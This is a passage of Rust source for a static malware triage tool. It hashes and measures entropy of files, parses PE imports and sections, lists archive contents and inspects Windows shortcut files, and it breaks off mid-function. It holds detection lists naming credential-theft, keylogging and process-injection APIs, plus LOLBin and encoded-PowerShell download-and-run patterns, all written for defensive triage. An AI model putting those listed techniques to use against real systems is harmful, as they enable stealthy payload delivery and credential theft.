//! Native Rust static triage: hashes, entropy, PE analysis (goblin), Authenticode, ZIP, IOCs & VirusTotal YARA-X.

use anyhow::{Context, Result};
use chrono::{DateTime, TimeZone, Utc};
use goblin::pe::PE;
use md5::Md5;
use regex::bytes::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha1::Sha1;
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fs::{self, File};
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex, OnceLock};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PeSectionInfo {
    pub name: String,
    pub virtual_size: u32,
    pub raw_size: u32,
    pub entropy: f64,
    pub permissions: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PeAnalysis {
    pub architecture: String,
    pub subsystem: String,
    pub is_dll: bool,
    pub is_dotnet: bool,
    pub compile_time_utc: String,
    pub timestamp_anomaly: Option<String>,
    pub has_embedded_signature_table: bool,
    pub tls_callbacks_present: bool,
    pub total_imports: usize,
    pub imported_dll_count: usize,
    pub imported_dlls_sample: Vec<String>,
    pub suspicious_api_imports: BTreeMap<String, Vec<String>>,
    pub sections: Vec<PeSectionInfo>,
    pub rwx_sections: Vec<String>,
    pub high_entropy_sections: Vec<String>,
    pub packer_hints: Vec<String>,
    pub likely_packed: bool,
    pub overlay_size_bytes: u64,
    pub overlay_size_human: String,
    pub overlay_ratio_percent: f64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ArchiveAnalysis {
    #[serde(default)]
    pub format_note: String,
    pub total_entries: usize,
    pub is_password_protected: bool,
    pub encrypted_entry_count: usize,
    pub risky_nested_files: Vec<String>,
    pub sample_entries: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LnkAnalysis {
    pub target_path: Option<String>,
    pub relative_path: Option<String>,
    pub arguments: Option<String>,
    pub working_dir: Option<String>,
    pub icon_location: Option<String>,
    pub show_command: String,
    pub suspicious_indicators: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StringRedFlag {
    pub indicator: String,
    pub severity: String,
    pub evidence: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IocStrings {
    pub scanned_partially: bool,
    pub external_urls: Vec<String>,
    pub external_ips: Vec<String>,
    pub suspicious_string_hits: Vec<StringRedFlag>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct YaraMatch {
    pub rule: String,
    pub category: String,
    pub severity: String,
    pub description: String,
    pub matched_patterns: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct YaraScanReport {
    pub engine: String,
    pub available: bool,
    pub rule_files: Vec<String>,
    #[serde(default)]
    pub loaded_rule_count: usize,
    pub matches: Vec<YaraMatch>,
    pub errors: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LocalStaticReport {
    pub file_name: String,
    pub file_path: String,
    pub extension: String,
    pub sha256: String,
    pub sha1: String,
    pub md5: String,
    pub size_bytes: u64,
    pub size_human: String,
    pub magic_hex: String,
    pub detected_format: String,
    pub overall_entropy: f64,
    pub authenticode: Value,
    pub pe_analysis: Option<PeAnalysis>,
    pub archive_analysis: Option<ArchiveAnalysis>,
    #[serde(default)]
    pub lnk_analysis: Option<LnkAnalysis>,
    pub ioc_strings: IocStrings,
    pub yarax: YaraScanReport,
}

pub fn format_size(num_bytes: u64) -> String {
    let mut size = num_bytes as f64;
    for unit in ["B", "KB", "MB", "GB", "TB"] {
        if size < 1024.0 || unit == "TB" {
            return if unit == "B" {
                format!("{num_bytes} B")
            } else {
                format!("{size:.2} {unit}")
            };
        }
        size /= 1024.0;
    }
    format!("{num_bytes} B")
}

fn entropy_from_counts(counts: &[u64; 256], total: u64) -> f64 {
    if total == 0 {
        return 0.0;
    }
    let total_f = total as f64;
    let mut ent = 0.0;
    for &c in counts {
        if c > 0 {
            let p = c as f64 / total_f;
            ent -= p * p.log2();
        }
    }
    (ent * 10000.0).round() / 10000.0
}

fn slice_entropy(data: &[u8]) -> f64 {
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    entropy_from_counts(&counts, data.len() as u64)
}

fn detect_format(magic: &[u8], ext: &str) -> String {
    if magic.starts_with(b"MZ") {
        return "Windows PE Executable / DLL (MZ)".into();
    }
    if magic.starts_with(b"PK\x03\x04") {
        let e = if ext.is_empty() { ".zip" } else { ext };
        return format!("ZIP / Office / JAR Archive ({e})");
    }
    if magic.starts_with(b"7z\xbc\xaf\x27\x1c") {
        return "7-Zip Archive".into();
    }
    if magic.starts_with(b"Rar!\x1a\x07") {
        return "RAR Archive".into();
    }
    if magic.starts_with(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]) {
        return format!("Windows Installer / OLE Compound File ({ext})");
    }
    if magic.starts_with(b"%PDF-") {
        return "PDF Document".into();
    }
    if magic.starts_with(&[0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]) {
        return "PNG Image".into();
    }
    if magic.starts_with(&[0xFF, 0xD8, 0xFF]) {
        return "JPEG Image".into();
    }
    if magic.starts_with(b"\x7fELF") {
        return "Linux ELF Binary".into();
    }
    if magic.starts_with(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]) {
        return "Windows Shortcut (.lnk)".into();
    }
    if matches!(
        ext,
        ".ps1" | ".bat" | ".cmd" | ".vbs" | ".js" | ".py" | ".hta" | ".reg"
    ) {
        return format!("Script / Text File ({ext})");
    }
    let e = if ext.is_empty() { "no extension" } else { ext };
    format!("Unknown / Raw ({e})")
}

fn check_authenticode_signature(filepath: &Path) -> Value {
    if !cfg!(windows) {
        return json!({"Status": "UnsupportedOS"});
    }

    let ps_script = concat!(
        "$sig = Get-AuthenticodeSignature -LiteralPath $env:VT_TARGET_FILE; ",
        "[PSCustomObject]@{",
        "Status = [string]$sig.Status; ",
        "StatusMessage = [string]$sig.StatusMessage; ",
        "SignerSubject = if ($sig.SignerCertificate) { [string]$sig.SignerCertificate.Subject } else { $null }; ",
        "SignerIssuer = if ($sig.SignerCertificate) { [string]$sig.SignerCertificate.Issuer } else { $null }; ",
        "TimeStamper = if ($sig.TimeStamperCertificate) { [string]$sig.TimeStamperCertificate.Subject } else { $null }; ",
        "IsOSBinary = [bool]$sig.IsOSBinary",
        "} | ConvertTo-Json -Compress"
    );

    let mut cmd = Command::new("powershell");
    cmd.args(["-NoProfile", "-NonInteractive", "-WindowStyle", "Hidden", "-Command", ps_script])
        .env("VT_TARGET_FILE", filepath.as_os_str());
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW — never pop up a terminal window!
    }
    let out = cmd.output();

    match out {
        Ok(o) if o.status.success() => {
            let txt = String::from_utf8_lossy(&o.stdout).trim().to_string();
            serde_json::from_str(&txt).unwrap_or_else(|_| json!({"Status": "Unknown"}))
        }
        Ok(_) => json!({"Status": "CheckFailed"}),
        Err(e) => json!({"Status": "CheckFailed", "Error": e.to_string()}),
    }
}

fn classify_suspicious_api(func: &str) -> Option<&'static str> {
    match func {
        "VirtualAllocEx"
        | "WriteProcessMemory"
        | "CreateRemoteThread"
        | "CreateRemoteThreadEx"
        | "NtUnmapViewOfSection"
        | "ZwUnmapViewOfSection"
        | "QueueUserAPC"
        | "SetThreadContext"
        | "NtSetContextThread"
        | "ResumeThread"
        | "NtCreateThreadEx"
        | "RtlCreateUserThread"
        | "NtWriteVirtualMemory"
        | "NtAllocateVirtualMemory" => Some("process_injection"),

        "CryptUnprotectData"
        | "CredEnumerateA"
        | "CredEnumerateW"
        | "CredReadA"
        | "CredReadW"
        | "LsaRetrievePrivateData"
        | "NCryptDecrypt"
        | "VaultOpenVault"
        | "VaultEnumerateItems" => Some("credential_and_vault"),

        "SetWindowsHookExA"
        | "SetWindowsHookExW"
        | "GetAsyncKeyState"
        | "GetKeyState"
        | "GetKeyboardState"
        | "GetForegroundWindow"
        | "capCreateCaptureWindowA"
        | "capCreateCaptureWindowW"
        | "BitBlt"
        | "GetDC" => Some("surveillance_keylogger"),

        "CreateServiceA"
        | "CreateServiceW"
        | "ChangeServiceConfigA"
        | "ChangeServiceConfigW"
        | "OpenSCManagerA"
        | "OpenSCManagerW"
        | "StartServiceA"
        | "StartServiceW"
        | "RegSetValueExA"
        | "RegSetValueExW"
        | "RegCreateKeyExA"
        | "RegCreateKeyExW" => Some("persistence_and_services"),

        "URLDownloadToFileA"
        | "URLDownloadToFileW"
        | "URLDownloadToCacheFileA"
        | "URLDownloadToCacheFileW"
        | "InternetOpenA"
        | "InternetOpenW"
        | "InternetOpenUrlA"
        | "InternetOpenUrlW"
        | "HttpSendRequestA"
        | "HttpSendRequestW"
        | "InternetReadFile"
        | "WinHttpOpen"
        | "WinHttpConnect"
        | "WinHttpSendRequest"
        | "WinHttpReceiveResponse"
        | "WSAStartup"
        | "connect"
        | "send"
        | "recv"
        | "WSAConnect"
        | "DnsQuery_A"
        | "DnsQuery_W" => Some("network_and_download"),

        "IsDebuggerPresent"
        | "CheckRemoteDebuggerPresent"
        | "NtQueryInformationProcess"
        | "VirtualProtect"
        | "VirtualProtectEx"
        | "AdjustTokenPrivileges"
        | "LookupPrivilegeValueA"
        | "LookupPrivilegeValueW"
        | "SetProcessMitigationPolicy"
        | "EtwEventWrite"
        | "AmsiScanBuffer" => Some("evasion_and_privilege"),

        "OpenClipboard"
        | "GetClipboardData"
        | "SetClipboardData"
        | "AddClipboardFormatListener" => Some("clipboard_access"),

        "OpenProcess"
        | "ReadProcessMemory"
        | "CreateToolhelp32Snapshot"
        | "Process32First"
        | "Process32FirstW"
        | "Process32Next"
        | "Process32NextW"
        | "Module32First"
        | "Module32FirstW"
        | "Module32Next"
        | "Module32NextW" => Some("process_memory_access"),

        _ => None,
    }
}

fn packer_hint_for_section(name_lower: &str) -> Option<&'static str> {
    match name_lower {
        "upx0" | "upx1" | "upx2" => Some("UPX"),
        ".vmp0" | ".vmp1" | ".vmp2" => Some("VMProtect"),
        ".themida" => Some("Themida/WinLicense"),
        ".winlice" => Some("WinLicense"),
        ".enigma1" | ".enigma2" => Some("Enigma Protector"),
        ".mpress1" | ".mpress2" => Some("MPRESS"),
        ".aspack" | ".adata" => Some("ASPack"),
        ".nsp0" | ".nsp1" => Some("NsPack"),
        ".petite" => Some("Petite"),
        ".packed" => Some("Generic Packer"),
        ".obsidiu" => Some("Obsidium"),
        ".bind" => Some("SteamStub/Binder"),
        _ => None,
    }
}

fn analyze_pe(filepath: &Path, size_bytes: u64) -> Option<PeAnalysis> {
    // Avoid mapping massive >250MB installers completely into RAM for PE parsing
    if size_bytes < 64 || size_bytes > 250 * 1024 * 1024 {
        return None;
    }
    let mut f = File::open(filepath).ok()?;
    let mut mz = [0u8; 2];
    f.read_exact(&mut mz).ok()?;
    if &mz != b"MZ" {
        return None;
    }

    let bytes = fs::read(filepath).ok()?;
    let pe = PE::parse(&bytes).ok()?;

    let machine = pe.header.coff_header.machine;
    let architecture = match machine {
        0x014C => "x86 (32-bit)".to_string(),
        0x8664 => "x64 (64-bit)".to_string(),
        0xAA64 => "ARM64".to_string(),
        other => format!("0x{other:X}"),
    };

    let (subsystem, is_dotnet, has_sig_table, has_tls) =
        if let Some(opt) = pe.header.optional_header {
            let sub = match opt.windows_fields.subsystem {
                1 => "Native/Driver".to_string(),
                2 => "Windows GUI".to_string(),
                3 => "Windows Console".to_string(),
                10 => "EFI".to_string(),
                other => other.to_string(),
            };
            let dd = opt.data_directories;
            let dotnet = dd.get_clr_runtime_header().is_some();
            let sig = dd
                .get_certificate_table()
                .map(|c| c.size > 0)
                .unwrap_or(false);
            let tls = dd.get_tls_table().map(|t| t.size > 0).unwrap_or(false);
            (sub, dotnet, sig, tls)
        } else {
            ("Unknown".to_string(), false, false, false)
        };

    let ts = pe.header.coff_header.time_date_stamp as i64;
    let compile_dt: DateTime<Utc> = Utc
        .timestamp_opt(ts, 0)
        .single()
        .unwrap_or_else(|| Utc.timestamp_opt(0, 0).unwrap());
    let now = Utc::now();
    let timestamp_anomaly = if ts == 0 {
        Some("Zeroed compile timestamp (reproducible build or packer)".to_string())
    } else if compile_dt > now + chrono::Duration::days(2) {
        Some(format!(
            "Future compile timestamp ({}) — likely stomped",
            compile_dt.format("%Y-%m-%d %H:%M:%S UTC")
        ))
    } else if compile_dt < Utc.with_ymd_and_hms(1995, 1, 1, 0, 0, 0).unwrap() {
        Some(format!(
            "Unusually old compile timestamp ({}) — reproducible build or stomped",
            compile_dt.format("%Y-%m-%d %H:%M:%S UTC")
        ))
    } else {
        None
    };

    let mut sections = Vec::new();
    let mut rwx_sections = Vec::new();
    let mut high_entropy_sections = Vec::new();
    let mut packer_hints_set = BTreeSet::new();
    let mut max_raw_end: u64 = 0;

    for sec in &pe.sections {
        let name = String::from_utf8_lossy(&sec.name)
            .trim_end_matches('\0')
            .to_string();
        let raw_start = sec.pointer_to_raw_data as usize;
        let raw_size = sec.size_of_raw_data as usize;
        let raw_end = raw_start.saturating_add(raw_size).min(bytes.len());
        if (raw_end as u64) > max_raw_end {
            max_raw_end = raw_end as u64;
        }

        let ent = if raw_start < raw_end {
            slice_entropy(&bytes[raw_start..raw_end])
        } else {
            0.0
        };

        let ch = sec.characteristics;
        let is_read = (ch & 0x4000_0000) != 0;
        let is_write = (ch & 0x8000_0000) != 0;
        let is_exec = (ch & 0x2000_0000) != 0;
        let perms = format!(
            "{}{}{}",
            if is_read { 'R' } else { '-' },
            if is_write { 'W' } else { '-' },
            if is_exec { 'X' } else { '-' }
        );

        if is_write && is_exec {
            rwx_sections.push(name.clone());
        }
        if ent >= 7.2 {
            high_entropy_sections.push(format!("{name} ({ent})"));
        }
        if let Some(hint) = packer_hint_for_section(&name.to_lowercase()) {
            packer_hints_set.insert(hint.to_string());
        }

        sections.push(PeSectionInfo {
            name,
            virtual_size: sec.virtual_size,
            raw_size: sec.size_of_raw_data,
            entropy: ent,
            permissions: perms,
        });
    }

    let mut dlls = BTreeSet::new();
    let mut suspicious_api_imports: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for imp in &pe.imports {
        dlls.insert(imp.dll.to_string());
        if let Some(group) = classify_suspicious_api(&imp.name) {
            let entry = suspicious_api_imports.entry(group.to_string()).or_default();
            let fname = imp.name.to_string();
            if !entry.contains(&fname) {
                entry.push(fname);
            }
        }
    }

    let overlay_size_bytes = if max_raw_end > 0 && size_bytes > max_raw_end {
        size_bytes - max_raw_end
    } else {
        0
    };
    let overlay_ratio_percent = if size_bytes > 0 {
        ((overlay_size_bytes as f64 / size_bytes as f64) * 10000.0).round() / 100.0
    } else {
        0.0
    };

    let packer_hints: Vec<String> = packer_hints_set.into_iter().collect();
    let likely_packed = !packer_hints.is_empty()
        || (!high_entropy_sections.is_empty() && pe.imports.len() < 25 && !is_dotnet)
        || (!rwx_sections.is_empty() && !high_entropy_sections.is_empty());

    Some(PeAnalysis {
        architecture,
        subsystem,
        is_dll: pe.is_lib,
        is_dotnet,
        compile_time_utc: compile_dt.format("%Y-%m-%d %H:%M:%S UTC").to_string(),
        timestamp_anomaly,
        has_embedded_signature_table: has_sig_table,
        tls_callbacks_present: has_tls,
        total_imports: pe.imports.len(),
        imported_dll_count: dlls.len(),
        imported_dlls_sample: dlls.into_iter().take(200).collect(),
        suspicious_api_imports,
        sections,
        rwx_sections,
        high_entropy_sections,
        packer_hints,
        likely_packed,
        overlay_size_bytes,
        overlay_size_human: format_size(overlay_size_bytes),
        overlay_ratio_percent,
    })
}

const ARCHIVE_RISKY_EXTS: &[&str] = &[
    ".exe", ".dll", ".sys", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse",
    ".wsf", ".wsh", ".hta", ".msi", ".msp", ".com", ".pif", ".lnk", ".cpl", ".reg", ".jar",
    ".py", ".iso", ".img", ".vhd",
];

fn find_7z_binary() -> Option<PathBuf> {
    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            let p = dir.join("tools").join("7z.exe");
            if p.is_file() {
                return Some(p);
            }
        }
    }
    for cand in [
        r"C:\Program Files\7-Zip\7z.exe",
        r"C:\Program Files (x86)\7-Zip\7z.exe",
    ] {
        let p = PathBuf::from(cand);
        if p.is_file() {
            return Some(p);
        }
    }
    if let Ok(path_env) = std::env::var("PATH") {
        for dir in std::env::split_paths(&path_env) {
            let p = dir.join("7z.exe");
            if p.is_file() {
                return Some(p);
            }
        }
    }
    None
}

fn analyze_archive(filepath: &Path, magic: &[u8], ext: &str) -> Option<ArchiveAnalysis> {
    // 1. Fast native Rust ZIP parser
    if let Ok(f) = File::open(filepath) {
        if let Ok(mut archive) = zip::ZipArchive::new(f) {
            let total = archive.len();
            let mut encrypted = 0usize;
            let mut risky = Vec::new();
            let mut sample = Vec::new();

            for i in 0..total {
                if let Ok(entry) = archive.by_index_raw(i) {
                    let name = entry.name().to_string();
                    if entry.encrypted() {
                        encrypted += 1;
                    }
                    if sample.len() < 25 {
                        sample.push(name.clone());
                    }
                    let lower = name.to_lowercase();
                    if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                        risky.push(name);
                    }
                }
            }

            return Some(ArchiveAnalysis {
                format_note: format!("ZIP Archive ({}) — native Rust", if ext.is_empty() { ".zip" } else { ext }),
                total_entries: total,
                is_password_protected: encrypted > 0,
                encrypted_entry_count: encrypted,
                risky_nested_files: risky,
                sample_entries: sample,
            });
        }
    }

    // 2. Extended archive / installer triage (.7z, .rar, .iso, .msi, .cab, .tar, .gz)
    let is_ext_archive = matches!(
        ext,
        ".7z" | ".rar" | ".iso" | ".img" | ".msi" | ".msp" | ".cab" | ".tar" | ".gz" | ".tgz" | ".xz" | ".bz2"
    ) || magic.starts_with(b"7z\xbc\xaf\x27\x1c")
        || magic.starts_with(b"Rar!\x1a\x07")
        || magic.starts_with(b"MSCF");

    if !is_ext_archive {
        return None;
    }

    // 2a. Prefer 7z.exe `l -slt` (handles .7z, .rar, .iso, .msi, .cab cleanly & detects encryption!)
    if let Some(seven_z) = find_7z_binary() {
        let mut cmd = Command::new(&seven_z);
        cmd.args(["l", "-slt", "-p-"])
            .arg(filepath);
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
        }
        if let Ok(out) = cmd.output() {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let mut entries: Vec<String> = Vec::new();
            let mut encrypted = 0usize;
            let mut cur_path: Option<String> = None;
            let mut in_list = false;

            for line in stdout.lines() {
                let t = line.trim();
                if t == "----------" {
                    in_list = true;
                    continue;
                }
                if !in_list {
                    continue;
                }
                if let Some(p) = t.strip_prefix("Path = ") {
                    cur_path = Some(p.to_string());
                    entries.push(p.to_string());
                } else if t == "Encrypted = +" && cur_path.is_some() {
                    encrypted += 1;
                }
            }

            let header_encrypted = stderr.to_lowercase().contains("wrong password")
                || stdout.to_lowercase().contains("encrypted = +");

            if !entries.is_empty() || header_encrypted {
                let mut risky = Vec::new();
                let mut sample = Vec::new();
                for name in &entries {
                    if sample.len() < 25 {
                        sample.push(name.clone());
                    }
                    let lower = name.to_lowercase();
                    if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                        risky.push(name.clone());
                    }
                }
                return Some(ArchiveAnalysis {
                    format_note: format!("Archive/Installer ({ext}) — inspected via 7z.exe"),
                    total_entries: entries.len(),
                    is_password_protected: encrypted > 0 || header_encrypted,
                    encrypted_entry_count: encrypted.max(if header_encrypted { 1 } else { 0 }),
                    risky_nested_files: risky,
                    sample_entries: sample,
                });
            }
        }
    }

    // 2b. Fallback: Windows 11 built-in `tar.exe -tf` (bsdtar/libarchive supports .7z, .rar, .iso, .cab, .tar, .gz)
    if cfg!(windows) && !matches!(ext, ".msi" | ".msp") {
        let mut cmd = Command::new("tar.exe");
        cmd.arg("-tf").arg(filepath);
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
        }
        if let Ok(out) = cmd.output() {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let entries: Vec<String> = stdout
                .lines()
                .map(|l| l.trim().to_string())
                .filter(|l| !l.is_empty())
                .collect();
            let pass_err = stderr.to_lowercase().contains("passphrase")
                || stderr.to_lowercase().contains("encrypted")
                || stderr.to_lowercase().contains("password");

            if !entries.is_empty() || pass_err {
                let mut risky = Vec::new();
                let mut sample = Vec::new();
                for name in &entries {
                    if sample.len() < 25 {
                        sample.push(name.clone());
                    }
                    let lower = name.to_lowercase();
                    if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                        risky.push(name.clone());
                    }
                }
                return Some(ArchiveAnalysis {
                    format_note: format!("Archive ({ext}) — inspected via Windows tar.exe"),
                    total_entries: entries.len(),
                    is_password_protected: pass_err,
                    encrypted_entry_count: if pass_err { entries.len().max(1) } else { 0 },
                    risky_nested_files: risky,
                    sample_entries: sample,
                });
            }
        }
    }

    // 2c. For MSI/OLE installers when 7z.exe isn't installed, still emit a basic MSI container card via raw string scan
    if matches!(ext, ".msi" | ".msp") {
        let bytes = fs::read(filepath).ok()?;
        let mut sample = Vec::new();
        let mut risky = Vec::new();
        let re = Regex::new(r"(?i)[A-Za-z0-9_\-.]{2,60}\.(?:exe|dll|ps1|bat|vbs|cmd|js|hta|scr|cab)").ok()?;
        let mut seen = BTreeSet::new();
        for m in re.find_iter(&bytes[..bytes.len().min(16 * 1024 * 1024)]) {
            let s = String::from_utf8_lossy(m.as_bytes()).to_string();
            if seen.insert(s.to_lowercase()) {
                if sample.len() < 25 {
                    sample.push(s.clone());
                }
                let lower = s.to_lowercase();
                if ARCHIVE_RISKY_EXTS.iter().any(|e| lower.ends_with(e)) && risky.len() < 30 {
                    risky.push(s);
                }
            }
        }
        return Some(ArchiveAnalysis {
            format_note: format!("Windows Installer ({ext}) — embedded payload references"),
            total_entries: seen.len(),
            is_password_protected: false,
            encrypted_entry_count: 0,
            risky_nested_files: risky,
            sample_entries: sample,
        });
    }

    None
}

/// Native Rust MS-SHLLINK (`.lnk` Windows Shortcut) parser to expose hidden PowerShell / mshta / cmd traps.
fn analyze_lnk(filepath: &Path, magic: &[u8], ext: &str) -> Option<LnkAnalysis> {
    let is_lnk = magic.starts_with(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00])
        || ext == ".lnk";
    if !is_lnk {
        return None;
    }
    let data = fs::read(filepath).ok()?;
    if data.len() < 76 || u32::from_le_bytes([data[0], data[1], data[2], data[3]]) != 0x0000_004C {
        return None;
    }

    let flags = u32::from_le_bytes([data[20], data[21], data[22], data[23]]);
    let show_cmd_raw = u32::from_le_bytes([data[60], data[61], data[62], data[63]]);
    let show_command = match show_cmd_raw {
        0 => "SW_HIDE (Hidden Window!)".to_string(),
        1 => "SW_SHOWNORMAL".to_string(),
        2 => "SW_SHOWMINIMIZED (Minimized)".to_string(),
        3 => "SW_SHOWMAXIMIZED".to_string(),
        7 => "SW_SHOWMINNOACTIVE (Minimized/Stealth)".to_string(),
        other => format!("Unknown ({other})"),
    };

    let has_target_id_list = (flags & 0x01) != 0;
    let has_link_info = (flags & 0x02) != 0;
    let has_name = (flags & 0x04) != 0;
    let has_rel_path = (flags & 0x08) != 0;
    let has_work_dir = (flags & 0x10) != 0;
    let has_args = (flags & 0x20) != 0;
    let has_icon = (flags & 0x40) != 0;
    let is_unicode = (flags & 0x80) != 0;

    let mut pos = 76usize;
    if has_target_id_list && pos + 2 <= data.len() {
        let id_size = u16::from_le_bytes([data[pos], data[pos + 1]]) as usize;
        pos = pos.saturating_add(2).saturating_add(id_size).min(data.len());
    }

    let mut target_path: Option<String> = None;
    if has_link_info && pos + 4 <= data.len() {
        let info_size = u32::from_le_bytes([data[pos], data[pos + 1], data[pos + 2], data[pos + 3]]) as usize;
        let info_end = pos.saturating_add(info_size).min(data.len());
        if info_size >= 28 && pos + 20 <= info_end {
            let local_base_off = u32::from_le_bytes([
                data[pos + 16],
                data[pos + 17],
                data[pos + 18],
                data[pos + 19],
            ]) as usize;
            if local_base_off > 0 && pos + local_base_off < info_end {
                let slice = &data[pos + local_base_off..info_end];
                if let Some(nul) = slice.iter().position(|&b| b == 0) {
                    let s = String::from_utf8_lossy(&slice[..nul]).trim().to_string();
                    if !s.is_empty() {
                        target_path = Some(s);
                    }
                }
            }
        }
        pos = info_end;
    }

    let read_counted_str = |buf: &[u8], cursor: &mut usize| -> Option<String> {
        if *cursor + 2 > buf.len() {
            return None;
        }
        let char_count = u16::from_le_bytes([buf[*cursor], buf[*cursor + 1]]) as usize;
        *cursor += 2;
        if is_unicode {
            let byte_len = char_count.saturating_mul(2);
            if *cursor + byte_len > buf.len() {
                return None;
            }
            let u16s: Vec<u16> = buf[*cursor..*cursor + byte_len]
                .chunks_exact(2)
                .map(|c| u16::from_le_bytes([c[0], c[1]]))
                .collect();
            *cursor += byte_len;
            Some(String::from_utf16_lossy(&u16s))
        } else {
            if *cursor + char_count > buf.len() {
                return None;
            }
            let s = String::from_utf8_lossy(&buf[*cursor..*cursor + char_count]).to_string();
            *cursor += char_count;
            Some(s)
        }
    };

    if has_name {
        let _ = read_counted_str(&data, &mut pos);
    }
    let relative_path = if has_rel_path {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };
    let working_dir = if has_work_dir {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };
    let arguments = if has_args {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };
    let icon_location = if has_icon {
        read_counted_str(&data, &mut pos)
    } else {
        None
    };

    // Fallback: inspect ExtraData blocks for EnvironmentVariableDataBlock (signature 0xA0000001)
    if target_path.is_none() {
        let mut epos = pos;
        while epos + 8 <= data.len() {
            let blk_size = u32::from_le_bytes([data[epos], data[epos + 1], data[epos + 2], data[epos + 3]]) as usize;
            if blk_size < 8 || epos + blk_size > data.len() {
                break;
            }
            let sig = u32::from_le_bytes([data[epos + 4], data[epos + 5], data[epos + 6], data[epos + 7]]);
            if sig == 0xA000_0001 && blk_size >= 268 {
                let ansi_slice = &data[epos + 8..epos + 268];
                if let Some(nul) = ansi_slice.iter().position(|&b| b == 0) {
                    let s = String::from_utf8_lossy(&ansi_slice[..nul]).trim().to_string();
                    if !s.is_empty() {
                        target_path = Some(s);
                    }
                }
            }
            epos += blk_size;
        }
    }

    // Evaluate LNK trap / LOLBin red flags
    let mut suspicious_indicators = Vec::new();
    let combined = format!(
        "{} {} {}",
        target_path.as_deref().unwrap_or(""),
        relative_path.as_deref().unwrap_or(""),
        arguments.as_deref().unwrap_or("")
    );
    let low = combined.to_lowercase();

    if matches!(show_cmd_raw, 0 | 2 | 7) {
        suspicious_indicators.push(format!("Stealth execution window mode: {show_command}"));
    }

    const LNK_LOLBINS: &[(&str, &str)] = &[
        ("powershell", "Invokes PowerShell from shortcut"),
        ("pwsh", "Invokes PowerShell Core from shortcut"),
        ("cmd.exe", "Invokes Command Prompt (cmd.exe)"),
        ("cmd /c", "Invokes Command Prompt with /c execution"),
        ("mshta", "Invokes MSHTA HTML Application host (classic malware dropper)"),
        ("wscript", "Invokes Windows Script Host (wscript)"),
        ("cscript", "Invokes Windows Script Host (cscript)"),
        ("rundll32", "Invokes rundll32 DLL loader"),
        ("regsvr32", "Invokes regsvr32 COM scriptlet loader"),
        ("certutil", "Invokes certutil (often abused to download/decode payloads)"),
        ("bitsadmin", "Invokes bitsadmin background downloader"),
        ("curl ", "Invokes curl network download"),
        ("forfiles", "Invokes forfiles indirect command launcher"),
        ("conhost", "Invokes conhost stealth command wrapper"),
        ("msiexec", "Invokes msiexec installer"),
    ];
    for &(pat, desc) in LNK_LOLBINS {
        if low.contains(pat) {
            suspicious_indicators.push(desc.to_string());
        }
    }

    const LNK_FLAGS: &[(&str, &str)] = &[
        ("-enc", "Uses Base64-encoded PowerShell payload (-enc)"),
        ("-encodedcommand", "Uses Base64-encoded PowerShell payload (-EncodedCommand)"),
        ("-w hidden", "Attempts to hide PowerShell window (-w hidden)"),
        ("-windowstyle hidden", "Attempts to hide PowerShell window (-WindowStyle Hidden)"),
        ("iex", "Uses Invoke-Expression (IEX) dynamic code execution"),
        ("invoke-expression", "Uses Invoke-Expression dynamic code execution"),
        ("downloadstring", "Downloads and runs remote script in memory (DownloadString)"),
        ("http://", "Contains remote HTTP URL in shortcut command"),
        ("https://", "Contains remote HTTPS URL in shortcut command"),
    ];
    for &(pat, desc) in LNK_FLAGS {
        if low.contains(pat) && !suspicious_indicators.iter().any(|s| s == desc) {
            suspicious_indicators.push(desc.to_string());
        }
    }

    if let Some(ref args) = arguments {
        let leading_spaces = args.chars().take_while(|c| c.is_whitespace()).count();
        if leading_spaces >= 25 {
            suspicious_indicators.push(format!(
                "Arguments padded with {leading_spaces} leading spaces (classic trick to hide payload off-screen in Windows Properties!)"
            ));
        }
    }

    if let Some(ref icon) = icon_location {
        let low_icon = icon.to_lowercase();
        let runs_script_host = low.contains("powershell") || low.contains("cmd") || low.contains("mshta") || low.contains("wscript");
        if runs_script_host && (low_icon.contains("shell32.dll") || low_icon.contains("imageres.dll") || low_icon.contains("pdf") || low_icon.contains("word") || low_icon.contains("excel")) {
            suspicious_indicators.push(format!("Icon masquerading: uses '{}' while launching a script/command host", icon));
        }
    }

    Some(LnkAnalysis {
